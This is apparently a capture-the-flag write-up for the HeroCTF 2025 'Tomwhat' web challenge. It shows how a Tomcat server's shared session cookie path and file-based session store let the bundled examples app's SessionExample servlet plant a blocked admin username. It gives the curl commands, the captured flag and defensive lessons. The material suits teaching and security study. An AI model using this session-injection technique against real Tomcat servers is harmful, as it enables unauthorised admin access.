# Tomwhat - HeroCTF 2025 Writeup

**Category:** Web
**Difficulty:** Easy (379 points)
**Author:** Worty

## The Challenge

We're given a Tomcat web server with two apps:
- `/light/` - The "Light Side" where you can set a username
- `/dark/` - The "Dark Side" with an admin panel

The goal? Access `/dark/admin` as `darth_sidious` to get the flag.

The hint was: *"May The Force Be With You"*

## Initial Recon

Looking at the source code, there are two servlets:

**LightServlet** lets you set a username, BUT it blocks `darth_sidious`:
```java
if ("darth_sidious".equalsIgnoreCase(username)) {
    req.setAttribute("error", "Forbidden username.");
    // rejected!
}
```

**AdminServlet** shows the flag only if your username is `darth_sidious`:
```java
if ("darth_sidious".equalsIgnoreCase(username)) {
    html.append("Welcome Lord Sidious, Vador says: Hero{flag}");
}
```

So we need `darth_sidious` as our username, but the Light Side won't let us set it. Classic catch-22.

## The Interesting Config

Looking at `run.sh`, there's some spicy Tomcat configuration:

```bash
# All apps share the same session cookie path
sessionCookiePath="/"

# Sessions are persisted to a shared directory
<Manager className="org.apache.catalina.session.PersistentManager">
    <Store className="org.apache.catalina.session.FileStore"
           directory="/usr/local/tomcat/temp/sessions"/>
</Manager>
```

This means **ALL webapps on the server share the same session**. If I set something in one app's session, other apps can see it too.

## Finding the Bypass

I spent way too long trying unicode bypasses, parameter pollution, and other tricks. Then I checked what other apps were on the server:

```
/light/
/dark/
/examples/    <-- wait what
/manager/
/docs/
```

Tomcat ships with an **examples** webapp that has demo servlets. One of them is `SessionExample` - and it lets you set ANY session attribute you want!

## The Exploit

The attack is dead simple:

1. **Use the examples app** to set `username=darth_sidious` in your session
2. **Visit the dark side admin** - it reads from the same shared session
3. **Profit!**

```bash
# Set the forbidden username via the examples app (no filtering here!)
curl -c cookies.txt -X POST \
  -d "dataname=username&datavalue=darth_sidious" \
  "http://dyn07.heroctf.fr:13840/examples/servlets/servlet/SessionExample"

# Now access the admin panel with our "evil" session
curl -b cookies.txt "http://dyn07.heroctf.fr:13840/dark/admin"
```

Output:
```html
<html><body><h1>Admin Panel</h1>
<p>Welcome Lord Sidious, Vador says: Hero{a2ae73558d29c6d438353e2680a90692}.</p>
</body></html>
```

## Flag

```
Hero{a2ae73558d29c6d438353e2680a90692}
```

## Lessons Learned

1. **Shared sessions are dangerous** - When you configure `sessionCookiePath="/"`, ALL apps share session data. One weak app compromises everything.

2. **Remove example apps in production** - Tomcat's examples webapp has servlets that can do things you don't want attackers doing.

3. **Defense in depth** - The Light Side's filter was useless because there was another path to set the session attribute.

The challenge name "Tomwhat" was a hint - as in "Tom(cat)... what else is running?" And "May The Force Be With You" was about using the *force* of the examples app to bypass the restriction.

Pretty fun challenge once you stop overthinking it!
